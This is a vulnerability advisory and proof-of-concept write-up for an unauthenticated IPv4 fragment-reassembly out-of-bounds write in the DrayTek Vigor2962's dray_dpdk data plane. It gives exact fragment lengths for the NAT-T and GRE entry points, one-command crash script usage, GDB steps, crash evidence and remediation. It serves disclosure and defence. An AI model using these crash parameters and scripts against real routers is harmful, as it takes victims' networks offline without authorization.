# DrayTek Vigor2962 MUSDK IPv4 Fragment Reassembly OOB Write Leading to dray_dpdk Crash

- Product: DrayTek Vigor2962
- Firmware: 4.4.6.4
- Vulnerability Title: MUSDK IPv4 Fragment Reassembly OOB Write (NAT-T / GRE Entry Points) Leading to dray_dpdk Crash
- Case ID: DRV2962-0001
- Affected Models: Vigor2962 series (validated on Vigor2962 running 4.4.6.4)
- Fixed Firmware Version: none tested in this case
- Status: confirmed (dynamic validation on a physical device)

## 1. Executive Summary

The DrayTek Vigor2962 `dray_dpdk` user-space data plane (MUSDK/NETA) contains a
length-validation flaw in `M_ipv4_do_reassembly`. Two IPv4 fragments can make the
reassembly `memcpy` copy more bytes than the destination mbuf data room holds,
writing into adjacent `pktmbuf` pool objects.

Two **default-configuration WAN entry points** reach the same vulnerable
`memcpy`:

1. **NAT-T entry** — IPv4 protocol 17 with UDP destination port 4500, using two
   IPv4 fragments. No IPsec SA, peer, credential, or IPv6 configuration is
   required. This is the recommended primary entry because it is a default WAN
   parser path for NAT-T/IPsec pass-through. PoC: `poc/poc_natt_crash.py`.
2. **GRE entry** — IPv4 protocol 47 carrying a GRE header with protocol
   `0x880b` (PPTP GRE), using two IPv4 fragments. No PPTP session is required to
   reach the reassembly path. PoC: `poc/poc_gre_crash.py`.

Both entries converge on the same `M_ipv4_do_reassembly` `memcpy` at
`0x4a31d0` and the same downstream crash site at `PC=0x7af300`
(`ldrh w0,[x20,#18]`). They are entry points to one root cause, not separate
vulnerabilities.

The trigger has two distinct forms:

- **Controlled precise OOB**: `N=1..1462` fully controlled bytes beginning at
  `head+2176`; `memcpy` length `N+4`; no `uint16` wrap. Used to validate the
  write primitive with GDB.
- **`uint16` wrap / uncontrolled overflow**: the `v5` length guard wraps as a
  16-bit value and accepts declared second-fragment lengths up to `65515`.
  The maximum single-datagram write ends at `head+65763` (about 63.6 KB of OOB).
  The PoC variants are:
  - `maxlen`: `L=65515` (maximum 16-bit `memcpy` length; OOB content comes from a
    source OOB read);
  - `maxctrl`: `L=63975`, maximum write reach `head+65763`, first 1078 OOB bytes
    controlled, remainder source OOB read;
  - `large`: historical wrap geometry `L=64535`, write reach `head+65763`, first
    518 OOB bytes controlled.

Confirmed impact on physical 4.4.6.4 hardware:

- an unauthenticated WAN-side raw Ethernet packet pair reaches the vulnerable
  `memcpy` with attacker-controlled declared lengths;
- with normal in-flight TX mbufs present (created by ordinary default-config
  LAN→WAN forwarding traffic), a **single** maximum-overflow NAT-T datagram
  crashes `dray_dpdk` with `SIGSEGV` at `PC=0x7af300`; monitor records
  `dpdk_dies_Process Die` and writes a core; LAN management goes offline;
- `dray_dpdk` is restarted by the device monitor, but LAN connectivity requires a
  power cycle in the observed runs; WAN80 may remain reachable;
- no authenticated session, no IPsec/PPTP configuration, and no user interaction
   are required;
- RCE has not been demonstrated; the confirmed impact is an OOB write and
  remote process crash/DoS.

**Validation environment:** all dynamic validation in this case was performed on
physical Vigor2962 hardware (Armada 3720, Linux host + MUSDK/NETA + `dray_dpdk`)
running firmware 4.4.6.4. The research workspace's current QEMU emulation
(`emulation/linux-then-drayos`, not included in this repository) boots the outer
Linux and DrayOS guests over VirtIO and explicitly skips MUSDK/DPDK; it does not
start `dray_dpdk`, and neither the OOB write nor the TX-completion crash site is
reachable there. See [Validation environment and emulation boundary](#55-validation-environment-and-emulation-boundary).

A copy-paste, one-command crash PoC is provided in [§3](#3-poc).

## 2. Preconditions

- Target WAN1 is reachable at Layer 2 from the validation host; raw Ethernet
  frame injection is used (root/CAP_NET_RAW).
- Target runs firmware **4.4.6.4** with default WAN configuration.
- No authentication, IPsec SA/peer, WireGuard peer, or PPTP session is required.
- For the **controlled OOB write** and `maxlen`/`maxctrl` write verification, one
  datagram is sufficient and no active traffic is required.
- For the **single-datagram crash**, in-flight TX mbufs must exist in the shared
  `pktmbuf` pool. This is not a device configuration change: the PoC creates them
  with normal default-config LAN→WAN UDP forwarding load and rotates the WAN RX
  ring with benign UDP frames. The trigger itself is still exactly **one** OOB
  datagram; there is no repeated OOB trigger loop.
- A LAN-side client/generator is needed for that normal forwarding load. The
  validation host can be dual-homed, or `--no-lan-load` can be used while an
  external LAN client generates the forwarding load.
- A power-cycle mechanism (smart switch/PDU or equivalent) is recommended:
  `dray_dpdk` processes are restarted by the device monitor after a crash, but
  LAN management remained offline in observed runs until power cycle.
- Optional device-side GDB/core access is only needed for the evidence in
  §6; it is not required for acceptance validation (which uses the LAN ping
  indicator) and is not part of the attack surface.

## 3. PoC

### 3.1 One-command crash demo (NAT-T, recommended)

On the WAN-side Linux validation host, from the repository root `cd` into `poc/`
and pass only the target WAN IPv4 address. Prerequisites: WAN1 reachable at L2, firmware 4.4.6.4 default
configuration, and the LAN client netns `lancli` described in
[§5.2](#52-prepare-the-lan-side-normal-forwarding-load). If the LAN client is
external, add `--no-lan-load` and generate normal LAN→WAN forwarding load
yourself.

```bash
cd cases/DRV2962-0001-MUSDK-ipv4-fragment-reassembly-oob/poc
sudo python3 poc_natt_crash.py 192.168.8.105
```

That is the complete trigger. The script automatically:

- discovers the WAN interface, source IPv4 and target WAN MAC from the route,
  neighbour table and ARP (`--iface/--src-ip/--dst-mac` are optional overrides);
- starts the normal default-config LAN→WAN forwarding load through the
  pre-configured `lancli` netns and a UDP sink, then sends 3000 benign WAN RX
  rotation frames;
- sends **exactly one** NAT-T `maxctrl` OOB datagram (two fragments,
  `T1=1580`, `T2=63995`, `L=63975`, write end `head+65763`).

Expected output (trimmed from the physical 4.4.6.4 validation run):

```text
[*] Resolving 192.168.8.105 MAC via ARP on enp5s0 ...
[*] target=192.168.8.105 iface=enp5s0 src=192.168.8.102 dst_mac=14:49:bc:a3:c4:a1
[+] entry=natt mode=maxctrl ... memcpy_len=63975 v5_wrapped=5
[*] LAN ping baseline OK: 192.168.1.1 replies from netns lancli
[+] WAN RX ring rotation: 3000 benign UDP frames sent (payload 'Q')
[+] Sent ONE OOB datagram mode=maxctrl ident=0xcfa7
[+] LAN->WAN normal forwarded load received: 55873 packets / 78222200 bytes
[+] CRASH INDICATOR: LAN ping 192.168.1.1 stopped replying after trigger (LAN management down). Power-cycle to recover.
[+] Done: crash indicated by lost LAN ping.
```

**What the output lines mean**

| Output | Meaning |
|---|---|
| `[*] target=... iface=... src=... dst_mac=...` | Target WAN IP; auto-detected outgoing WAN interface; chosen source IPv4; auto-resolved target WAN MAC. |
| `[*] Resolving ... MAC via ARP ...` | Neighbour cache miss; the script sent an ARP request. The line is omitted when the MAC is already cached. |
| `[*] LAN ping baseline OK ...` | The DUT LAN gateway replied from the LAN netns before the trigger; this establishes the crash-indicator baseline. |
| `[+] WAN RX ring rotation ...` | 3000 benign UDP frames (payload `'Q'`) were sent to rotate the WAN RX ring. This is normal traffic, not an exploit payload. |
| `[+] Sent ONE OOB datagram ...` | Exactly one malicious two-fragment IPv4 datagram was sent; `ident` is its IPv4 identification field, `mode=maxctrl` is the maximum-write-reach geometry. |
| `[+] LAN->WAN normal forwarded load received ...` | Normal LAN→WAN UDP traffic (payload `'Z'`, from the LAN netns) reached the WAN-side sink. It confirms in-flight TX mbufs were present. This is not exploit traffic. |
| `[+] CRASH INDICATOR ...` | The LAN ping stopped replying after the trigger: the primary crash indicator. LAN management is down; power-cycle to recover. |
| `[-] NO CRASH INDICATOR ...` | The LAN ping still replies: no crash on this run (the single-datagram placement can miss); check the normal load and rerun once. |
| `[+] Done ...` | The script finished and reports the LAN-ping result (`crash indicated` / `no crash confirmed`). |

**How to confirm the crash (acceptance indicator)**

- **Primary indicator: LAN ping stops.** The script automatically pings the DUT
  LAN gateway from the LAN netns before and after the trigger and prints
  `CRASH INDICATOR` or `NO CRASH INDICATOR`. You can also leave an independent
  ping running in a second terminal before starting the PoC:

  ```bash
  # second terminal, running for the whole test
  sudo ip netns exec lancli ping 192.168.1.1
  ```

  Replies should continue before the run and stop when `dray_dpdk` crashes; they
  return after the power cycle. Use the DUT LAN management IP if it is not
  `192.168.1.1`.
- **Do not use WAN-side ping/TCP as the sole crash indicator.** WAN80
  (`ping 192.168.8.105` / TCP 80) may remain reachable after the crash; LAN
  management is the affected path.
- If the script prints `NO CRASH INDICATOR` (or the second-terminal ping keeps
  replying), the crash did not happen on that run; check that the normal LAN→WAN
  load was active and rerun the same single-datagram command once after recovery.
- **Power-cycle restores LAN**: after the cycle, LAN ping replies again. A cold
  cycle may reset the device RTC to 2000; this does not affect the crash result.
- Device-side monitor records (`Process Die`) and core dumps are **supporting
  evidence** included under `artifacts/`; they are not required for acceptance
  testing, and the crash check above uses only LAN reachability (no CLI access).

Validated on physical 4.4.6.4: the one-command flow produced monitor
`Process Die` records (for example `20261224_113608`, `dray_dpdk` PID
1462→2458, crash PC `0x7af300`); the LAN-ping-indicator build was re-run and
printed `CRASH INDICATOR`, with LAN ping failing and WAN80 still reachable.
The OOB trigger is a single datagram; if a run misses, recover and run the same
command again (there is no OOB loop in the script).

`--print-only` previews geometry and plan without sending.


### 3.2 Other scripts

Every script takes the target WAN IP as its only required argument; commands
below are run from `poc/`. Crash demo: `poc_natt_crash.py`; the others are for
the second entry or GDB/write-primitive verification.

| Script | Entry | Purpose | Usage |
|---|---|---|---|
| `poc_natt_crash.py` | NAT-T | **Single-datagram crash (recommended demo)** | `sudo python3 poc_natt_crash.py <TARGET_WAN_IP>` |
| `poc_gre_crash.py` | GRE | Same single-datagram crash, second default entry | `sudo python3 poc_gre_crash.py <TARGET_WAN_IP>` |
| `poc_natt_precise_oob.py` | NAT-T | Controlled precise OOB write (`N=1..1462`) | `sudo python3 poc_natt_precise_oob.py <TARGET_WAN_IP> --oob-len 64` |
| `poc_gre_precise_oob.py` | GRE | Controlled precise OOB write | `sudo python3 poc_gre_precise_oob.py <TARGET_WAN_IP> --oob-len 64` |
| `poc_natt_max_oob.py` | NAT-T | Max-length / wrap OOB modes | `sudo python3 poc_natt_max_oob.py <TARGET_WAN_IP> --mode maxlen` |
| `poc_gre_max_oob.py` | GRE | Max-length / wrap OOB modes | `sudo python3 poc_gre_max_oob.py <TARGET_WAN_IP> --mode maxlen` |

All scripts share `musdk_fragment_oob_common.py` (frame builder, auto-discovery,
crash harness). `--mode` accepts `maxlen` (L=65515), `maxctrl` (max write reach,
default for crash) and `large`. `--print-only` only prints geometry/plan. Details of the
frames and crash path are in [§4](#4-root-cause-analysis) and [§5](#5-real-device-validation-procedure).

## 4. Root Cause Analysis

### 4.1 Data path and entry points

```text
WAN1 physical port
  -> NETA / MUSDK / net_mvneta (user-space DPDK data plane)
  -> dray_dpdk IPv4_parser (0x4ab098)
  -> M_ipv4_frag_collect (0x4a2b10)
       NAT-T queue caller: callsites 0x4a38b8 / 0x4a3914
       GRE queue caller:   callsite 0x4a3d24
  -> M_ipv4_do_reassembly (0x4a30b0)
  -> memcpy at 0x4a31d0 (destination OOB write)
  -> shared pktmbuf pool
  -> TX completion loop: neta_ppio_get_num_outq_done (0x892940)
  -> PC 0x7af300: ldrh w0,[x20,#18]  (SIGSEGV)
```

![Root cause and crash dataflow](dataflow.png)

Vector sources: [`dataflow.svg`](dataflow.svg), [`topology.svg`](topology.svg).

- NAT-T is IPv4 protocol 17 with UDP destination port 4500. The first fragment
  carries the UDP/4500 header; later fragments are raw IP payload continuations.
  No valid ESP header or IPsec SA is required to reach the parser and reassembly
  path.
- GRE is IPv4 protocol 47; the first payload carries GRE `0x880b`. The GRE queue
  caller and the NAT-T/IPsec queue caller both call the same
  `M_ipv4_do_reassembly`. The PPTP data-channel queue does not call this
  reassembly function; the outer GRE parser path above does.
- The same `M_ipv4_do_reassembly` is also used by configured IPsec-policy and
  WireGuard paths; those require non-default configuration and are not separate
  OOB points. Both default reachable entries end at the same `memcpy` and the same
  crash site, so they are documented as one case (one root cause, one crash
  location), not as multiple findings.

### 4.2 Vulnerable length arithmetic

The vulnerable `memcpy` uses four length values from different domains:

```c
/* first fragment: actual L3 length and declared total_length */
mtd_len_first;                 /* actual first L3 length */
T1;                            /* declared first IPv4 total_length */
first_end = T1 - 20;           /* declared first IP payload end */

/* second fragment: declared and actual payload */
L = T2 - 20;                   /* declared second IP payload length */
second_actual;                 /* bytes actually present in second mbuf */

v5 = (uint16_t)(208 + mtd_len_first + L - 128);
if (v5 > 0x800) return 0;      /* uint16 wrap bypasses this guard */

dest = head_buf + 208 + 20 + first_end;  /* = head + 208 + T1 */
len  = L;
src  = second_buf + 208 + 20;            /* actual fragment data */
memcpy(dest, src, len);
```

The collector requires the declared fragment chain to be complete and keeps the
declared end within the 16-bit IP total range. It does **not** ensure that
`dest + len` stays inside the first mbuf's 2176-byte data room (or that the
source fragment actually contains `len` bytes).

Buffer geometry on 4.4.6.4 (observed with GDB):

```text
mbuf data buffer length = 0x880 = 2176
data_off                 = 208
OOB start                = head + 2176
mbuf pool                = 8192 objects, ~0xA40 stride (0x40 header + 0x80 mbuf
                           + 0x100 priv + 0x880 data)
```

The destination is relative to the first fragment's mbuf head; it is not an
arbitrary address. `T1` moves `dest`, `L` controls the copy length, and the
second fragment's actual payload controls only the initial bytes copied.

Trigger modes validated on 4.4.6.4:

| Mode | First frame / T1 | Second fragment | memcpy len | dest | copy end | Controlled OOB |
|---|---|---|---:|---|---:|---:|
| `precise` | F1=64, T1=1964 | offset=1944, T2=20+L | `L=N+4` (N≤1462) | head+2172 | head+2172+L | N bytes, OOB starts head+2176 |
| `maxlen` | F1=1500, T1=28 | offset=8, T2=65535 | **65515** | head+236 | head+65751 | 0 (all source OOB read) |
| `maxctrl` | F1=1500, T1=1580 | offset=1560, T2=63995 | 63975 | head+1788 | **head+65763** | 1078 bytes, rest source OOB read |
| `large` | F1=1500, T1=1020 | offset=1000, T2=64555 | 64535 | head+1228 | head+65763 | 518 bytes, rest source OOB read |

Examples of the wrap arithmetic:

```text
maxlen:  v5 = (uint16)(208 + 1486 + 65515 - 128) = 1545  <= 0x800
maxctrl: v5 = (uint16)(208 + 1486 + 63975 - 128) =    5  <= 0x800
large:   v5 = (uint16)(208 + 1486 + 64535 - 128) =  565  <= 0x800
```

Bounds and constraints:

- `v5` is computed with 16-bit truncation; with a 1500-byte first frame, the
  sample `L` values wrap the guard into a small passing value.
- The collector's declared end must not wrap: `first_end + L <= 65535`, which is
  why `T2` is tuned in each mode.
- Per datagram, the maximum copy end is `head+65763`; the maximum `memcpy` length
  is `65515` (`maxlen`), but it ends slightly earlier and its OOB content comes
  entirely from a source OOB read. `maxctrl` keeps the maximum write end while
  retaining a controlled prefix.
- `precise` does not use `uint16` wrap: first actual 64B keeps `v5` small, first
  declared `T1=1964` moves `dest` to head+2172, and a 4-byte `PAD!` aligns the
  controlled OOB payload to `head+2176`. N is limited to 1462 by the 1500-byte
  second frame.

### 4.3 Crash mechanism in the TX completion loop

The OOB write lands inside the shared `pktmbuf` pool and overwrites adjacent
mbuf objects. When an active TX mbuf in the copied range has its `next` pointer
(`mbuf+0x50`) overwritten with nonzero OOB data, the TX completion loop walks
that pointer:

```text
neta_ppio_get_num_outq_done()
  -> completed TX mbuf
  -> x27 = [mbuf+0x50]       (next)
  -> x20 = x27
  -> loop back to 0x7af300
  -> ldrh w0,[x20,#18]       SIGSEGV
```

Confidence in this mechanism comes from the crash cores:

- NAT-T single-datagram core: `PC=0x7af300`, `x20/x27=0x5a5a...` — the byte
  pattern `'Z'` of the normal LAN→WAN forwarding payload used for grooming;
- GRE single-datagram core: `PC=0x7af300`, `x20/x27=0x4141...` — the `'A'`
  pattern from the fragment payload/OOB data;
- NAT-T loop core: `PC=0x7af300`, `x20/x27=0x46462d30412d3435` — ASCII-like
  bytes from the source OOB read;
- GRE and NAT-T both crash at the same `PC=0x7af300` and the same instruction;
  only the data patterns differ.

**Why an idle single datagram may not crash:** the OOB write is about 63 KB into
a roughly 21 MB `pktmbuf` pool, so it does not immediately hit an unmapped page.
The crash requires an active in-flight TX mbuf inside the written range. A
default-config LAN→WAN forwarding load creates those in-flight TX mbufs; benign
WAN RX frames rotate the RX ring so the trigger fragment's mbuf is freshly
placed near active pool objects. The crash script performs that normal-traffic
grooming and then sends **one** OOB datagram. In validation this crashed
`dray_dpdk` repeatedly; because mbuf placement is traffic/timing dependent, an
individual run can miss, in which case the single-datagram script may be run
again after recovery (there is no repeated OOB loop inside the script).

### 4.4 GDB confirmation of the write primitive

GDB at the `memcpy` call site `0x4a31d0` confirmed the arguments and readback:

| Entry | Mode | `x0` (dest) | `x2` (len) | Readback / result |
|---|---|---:|---:|---|
| NAT-T | precise N=64 | head+2172 | 68 | `NATT_VERIFY!` at dest+4 = head+2176 |
| GRE | precise N=1462 | head+2172 | 1466 | `GRE_V1462!` at dest+4 = head+2176 |
| NAT-T | maxlen | head+236 | **65515** | maximum 16-bit length accepted |
| NAT-T | maxctrl | head+1788 | 63975 | maximum write reach accepted |

See `artifacts/gdb-natt-precise-oob.txt`, `artifacts/gdb-gre-precise-oob.txt`,
and `artifacts/gdb-natt-max-hit-summary.txt`.


## 5. Real-Device Validation Procedure

![Validation topology](topology.png)

### 5.1 Hardware and topology

- **DUT:** physical DrayTek Vigor2962 on firmware 4.4.6.4.
- **WAN-side validation host (Linux):** one NIC connected to the DUT WAN1
  segment (example `enp5s0`); runs the raw-frame scripts as root.
- **LAN-side client:** a Linux netns/interface or separate host with an address
  on the DUT LAN (example `192.168.1.50/24`, gateway `192.168.1.1`). In the
  validation topology the same dual-homed Linux host uses a macvlan/netns
  `lancli` on its LAN NIC (example `enp6s0`) to generate normal LAN→WAN
  forwarding traffic. The traffic is ordinary default-config UDP forwarding to
  the WAN-side validation host address; it is not an exploit trigger.
- **Power recovery:** smart switch/PDU recommended after a crash.
- **Optional evidence access:** device-side debug/core collection for the
  evidence in §6; not required for acceptance validation (LAN ping indicator).

Firmware/target identity for this case:

```text
Firmware package: Vigor2962_v4.4.6.4.zip
  SHA-256 51db38bed6da631e0a69294677fc9ac00b4059f8def588ce6112f0065f912b29
Extracted firmware image: v2962_4464.all
  SHA-256 de4d5150573828efbd2c538d9e1dd3e43a41ddc1aa451575058c6e5a4289e85f
  MD5     0a35925b7e0e7a4d284bd429e7206c57
dray_dpdk (from 4.4.6.4 rootfs):
  MD5     6ad56a7fa8207212f6a60a7b72ef9ae3
  SHA-256 c294f094ea20ee59f23c4aa991b74b84b7f45b2ee0b51716e6b7fd25a64b6594
  ELF64 AArch64, stripped, dynamic
```

Extract `dray_dpdk` from the firmware image for GDB:
`/draytek/drayapp/dray_dpdk`.

### 5.2 Prepare the LAN-side normal forwarding load

The crash script starts the normal LAN→WAN forwarding load itself using a
netns. Example one-time setup for a dual-homed Linux validation host (skip if `lancli`
already exists; replace `enp6s0` with the LAN-side NIC and addresses as appropriate):

```bash
sudo ip netns add lancli
sudo ip link add lancli0 link enp6s0 type macvlan mode bridge
sudo ip link set lancli0 netns lancli
sudo ip netns exec lancli ip link set lo up
sudo ip netns exec lancli ip link set lancli0 up
sudo ip netns exec lancli ip addr add 192.168.1.50/24 dev lancli0
sudo ip netns exec lancli ip route add default via 192.168.1.1
sudo ip netns exec lancli ping -c1 192.168.1.1
sudo ip netns exec lancli ping -c1 192.168.8.102   # WAN-side lab host
```

The crash scripts use `--lan-netns lancli` by default; `--lan-dst` defaults to
the auto-detected WAN-side source IPv4 (`192.168.8.102` in this lab), with
`--lan-port 9999`, `--lan-duration 4`, `--lan-threads 2`. The script binds a UDP
sink on the WAN-side host and starts two UDP workers in the LAN netns; the
LAN→WAN forwarding path of the DUT carries the load to the WAN-side sink. Verify
that `ping 192.168.8.102` from `lancli` works before testing.

Crash indicator: the crash script pings the DUT LAN gateway (auto-detected from
the `lancli` default route, or `--lan-gw`) before and after the trigger. For an
independent indicator, leave this running in a second terminal during the test:

```bash
sudo ip netns exec lancli ping 192.168.1.1
```

If an external LAN client will generate the forwarding load instead, pass
`--no-lan-load` to the crash script and start that normal load yourself for the
duration of the test; the script will still perform RX rotation and send one OOB
datagram, but its automatic LAN ping check is skipped, so use the LAN ping
indicator above (or an equivalent LAN-side ping) to confirm the crash.

### 5.3 Verify controlled OOB write (optional, GDB)

1. Check the generated geometry without sending (from the case directory):

```bash
python3 poc/poc_natt_precise_oob.py <TARGET_WAN_IP> --print-only --oob-len 1462
python3 poc/poc_gre_precise_oob.py  <TARGET_WAN_IP> --print-only --oob-len 1462
python3 poc/poc_natt_max_oob.py     <TARGET_WAN_IP> --print-only --mode maxctrl
```

Expected: NAT-T/GRE precise `dest=head+2172`, `OOB_start=head+2176`,
`memcpy_len=1466`, `controlled_oob=1462`; `maxctrl` `dest=head+1788`,
`copy_end=head+65763`, `memcpy_len=63975`; `maxlen` `memcpy_len=65515`.

2. On a lab system with authorized GDB/core access, attach GDB to
   `dray_dpdk` (AArch64) and set hardware breakpoints at the `memcpy` call and
   return:

```gdb
hbreak *0x4a31d0
continue
# x0=dest, x1=src, x2=len
hbreak *0x4a31d4
continue
x/32bx $x0
```

3. Send one precise datagram from the WAN host, for example:

```bash
sudo python3 poc/poc_natt_precise_oob.py <TARGET_WAN_IP> --oob-len 64 --marker NATT_OOB_START!
```

Expected: `x2=68`; `dest+4` is `head+2176`; readback shows `NATT_OOB_START!` at
`dest+4`. For GRE N=1462, `x2=1466` and readback shows the marker at `head+2176`;
for `maxlen`/`maxctrl`, `x2=65515`/`63975`. Detach quickly after reading to
avoid pausing `dray_dpdk` heartbeat; do not use GDB for crash validation.

### 5.4 Single-datagram crash validation (recommended NAT-T entry)

1. Confirm LAN/WAN baseline with a LAN ping (`sudo ip netns exec lancli ping -c1
   192.168.1.1`) and check the target firmware is 4.4.6.4.
2. Run the single-script crash PoC once:

```bash
# from the case directory (or run `cd poc` and omit the `poc/` path prefix)
sudo python3 poc/poc_natt_crash.py 192.168.8.105
```

The script:

- checks LAN ping baseline from `lancli` (fails fast if LAN is already down);
- starts the normal LAN→WAN UDP forwarding load and its sink;
- sends 3000 benign WAN RX UDP frames (`payload 'Q'`) to rotate the RX ring;
- sends **one** NAT-T `maxctrl` OOB datagram (two fragments, `T1=1580`,
  `T2=63995`, `L=63975`, `copy_end=head+65763`);
- stops the LAN load and pings the LAN gateway again, printing
  `CRASH INDICATOR` or `NO CRASH INDICATOR`.

It does not loop the OOB trigger. `--print-only` shows geometry/plan without
sending. For the GRE entry, use the same command with `poc_gre_crash.py`.

3. **Confirm the crash using the LAN ping indicator** (no CLI access needed):

- The script prints `[+] CRASH INDICATOR: LAN ping <DUT LAN IP> stopped replying`
  when the crash is observed; an independent second-terminal ping
  (`sudo ip netns exec lancli ping 192.168.1.1`) also stops replying.
- WAN80 may stay reachable; do not use WAN ping/TCP as the sole crash indicator.
- If the script prints `NO CRASH INDICATOR`, or the independent LAN ping keeps
  replying, no crash occurred on that run; verify the normal LAN→WAN load and
  rerun the same command once after recovery.
- Device-side records (`Process Die` in `errorDetectedTimeLog`, core dump,
  GDB context) are supporting evidence in `artifacts/`; they are not needed for
  the acceptance check.

4. Recover with a power cycle/smart switch. After a cold power cycle the device
   RTC may show 2000; this is expected and does not affect the result. Confirm
   recovery by LAN ping replying again (and, if needed, WAN80).

5. Repeat the same single-datagram script only if a run misses (the script
   reports `NO CRASH INDICATOR`). Crash placement depends on active in-flight TX
   mbufs and traffic timing; observed single-datagram runs crashed repeatedly,
   but the PoC does not claim a deterministic crash on every idle-device
   attempt. The NAT-T path is the recommended primary validation; GRE is the
   second entry.

### 5.5 Validation environment and emulation boundary

**This case requires physical hardware for dynamic validation.**

- The research workspace's `emulation/linux-then-drayos` environment (not included
  in this repository) boots an ARM64 Linux guest and a DrayOS guest over QEMU
  `virt`/VirtIO. Its DPDK init script is overridden to print
  `Boot without DPDK (QEMU virt)` and return; QEMU `virt` does not provide
  Armada-3720 NETA/MUSDK devices, UIO drivers, `mv_neta_uio`/`mv_sam_uio`, or
  MUSDK hugepages, and `dray_dpdk` is never started.
- Consequently neither the `M_ipv4_do_reassembly` OOB write nor the
  `neta_ppio_get_num_outq_done` TX-completion crash loop exists in the current
  emulation. No QEMU/emulation reproduction is claimed for this case.
- Dynamic validation, GDB readback, crash cores, and the other evidence in this
  repository were collected on the physical device. A rehosting harness or
  a future Armada-3720 NETA/MUSDK machine model could reproduce parts of the
  memory corruption artificially, but would not be the same full data-plane
  crash path and is not included here.

### 5.6 Cleanup

Stop the LAN load/sink after the run; remove the temporary LAN netns/macvlan and
the UDP sink processes when done. Power-cycle the DUT after a crash before
returning it to service.

## 6. Evidence

All artifacts are under `artifacts/`; see `artifacts/README.md` for GDB commands
and decompression instructions.

| Evidence | Files | Key result |
|---|---|---|
| Precise controlled OOB | `gdb-natt-precise-oob.txt`, `gdb-gre-precise-oob.txt` | `x2=68` (NAT-T N=64) / `x2=1466` (GRE N=1462); marker written at `dest+4=head+2176`. |
| Maximum overflow modes | `gdb-natt-max-hit-summary.txt` | `maxlen` `x2=65515`; `maxctrl` `x2=63975`. |
| NAT-T single-datagram crash | `dray_dpdk-natt-single-crash.core.gz`, `gdb-natt-single-crash.txt` | `Process Die` at `20261224_092800`; PID 1462→3806; SIGSEGV `PC=0x7af300`; `x20/x27=0x5a...`. |
| GRE single-datagram crash | `dray_dpdk-gre-single-crash.core.gz`, `gdb-gre-single-crash.txt` | `Process Die` at `20261224_094748`; PID 1462→13816; SIGSEGV `PC=0x7af300`; `x20/x27=0x41...`. |
| Crash log excerpt | `errorDetectedTimeLog-excerpt.txt` | 4.4.6.4 `dpdk_dies_Process Die` records, including both single-datagram entries and the NAT-T loop cross-check. |
| Hashes | `SHA256SUMS` | Firmware, `dray_dpdk`, raw/compressed cores, GDB logs, and PoC scripts. |

Raw core sizes are 35,106,816 bytes; raw MD5/SHA-256 values are recorded in
`artifacts/SHA256SUMS`. The committed `.core.gz` files decompress to the raw
cores and are small enough for easy review. The `dray_dpdk` binary itself is not
redistributed here; extract it from the firmware image matching the hashes in
section 5.1.

Additional 4.4.6.4 validation runs that hit the same crash site:

- NAT-T loop cross-check: `20261224_091907` `Process Die`, core raw MD5
  `8c524f3ef0844e409c82ec17fb568cc2`, `PC=0x7af300`,
  `x20/x27=0x46462d30412d3435`;
- NAT-T single-datagram rerun after cold power cycle (device clock 2000):
  `20000101_000042` `Process Die`, core raw MD5
  `dce2c52653f803ac639868e22f1cd7c9`, `PC=0x7af300`,
  `x20/x27=0x5151...`;
- GRE single-datagram rerun through the public script: `20261224_095614`
  `Process Die`;
- one-command demo (`poc_natt_crash.py 192.168.8.105`): `20261224_113608`
  `Process Die`, PID 1462→2458 (record in `errorDetectedTimeLog-excerpt.txt`).

Core dumps were captured with `core_pattern=/app/core/%e.core`; the monitor
restarts `dray_dpdk` after `Process Die`. LAN did not recover automatically in
the observed single-datagram runs; WAN80 remained reachable.

## 7. Impact

- **Unauthenticated remote OOB write** in the MUSDK/DPDK user-space data plane
  (`dray_dpdk`) from WAN1, default configuration, no credentials.
- **Two default WAN parser entries** (NAT-T UDP/4500 and GRE proto47/0x880b)
  share the same vulnerable `memcpy`; configured IPsec/WireGuard paths share the
  same function.
- **Remote dray_dpdk crash / DoS:** with normal in-flight TX mbufs, one
  maximum-overflow datagram crashes the process at the TX completion loop and
  takes LAN management offline until recovery.
- **Memory corruption primitive:** controlled precise OOB writes up to 1462 bytes
  at `head+2176`; uint16-wrap mode writes up to 63.6 KB past the first buffer.
  The write destination is a relative offset into the mbuf pool, not an
  arbitrary address; attacker control of the OOB content is full for the first
  1462 bytes in precise mode and partial/read-derived in wrap modes.
- **RCE not demonstrated.** The crash occurs while following a corrupted
  `mbuf->next`; turning the corruption into controlled code execution would
  require a separate exploitation chain. The confirmed impact is OOB memory
  corruption and remote process crash/DoS.
- **One finding, one crash location:** NAT-T and GRE are entry points; the
  vulnerable instruction, corrupted object class, and crash PC are shared.
  Public material should not count them as separate root causes.

## 8. Remediation

- In `M_ipv4_do_reassembly`, compute all lengths in a non-truncating integer type
  and reject any fragment chain whose reassembled length or copy range does not
  fit the destination mbuf data room:
  - reject `first_end + L > buffer_capacity` (including 16-bit wrap cases);
  - recompute the actual available source length and reject `L > source_actual`;
  - validate `dest + len` against the first buffer's `buf_len` before `memcpy`.
- In `M_ipv4_frag_collect`, reject declared fragment lengths that are
  inconsistent with the actual mbuf data or with the declared IP total; do not
  allow the 2048-byte `v5` guard to be bypassed by 16-bit truncation.
- Harden TX completion against corrupted mbuf chain metadata (validate
  `next`/`nb_segs`/refcount before walking), and treat `dray_dpdk` crash/restart
  without automatic LAN recovery as a service-affecting failure.
- Workaround for environments that cannot patch immediately: filter or disable
  fragmented IPv4 WAN traffic for UDP/4500 NAT-T and for proto47/GRE at the WAN
  boundary, or ensure fragments are normalized before reaching `dray_dpdk`.
- No fixed 4.4.6.4 firmware build was available/tested in this case; verify any
  vendor fix with the GDB and crash evidence steps above.

## 9. References

- DrayTek Vigor2962 firmware 4.4.6.4 package (`Vigor2962_v4.4.6.4.zip`) and
  release note; provenance and hashes recorded in
  [`Firmwares/README.md`](../../Firmwares/README.md) and section 5.1.
- RFC 791 — Internet Protocol (IPv4 fragmentation and reassembly).
- RFC 3947 / RFC 3948 — NAT-Traversal negotiation and UDP encapsulation of ESP
  (UDP port 4500).
- RFC 2637 — Point-to-Point Tunneling Protocol (PPTP GRE, protocol `0x880b`).
- RFC 2784 — Generic Routing Encapsulation (GRE).
- DPDK `rte_mbuf` / mempool documentation and Marvell MUSDK NETA user-space data
  plane documentation (public references for the `pktmbuf` pool and
  `net_mvneta` context).
- Project case catalog: [`../../CATALOG.md`](../../CATALOG.md).
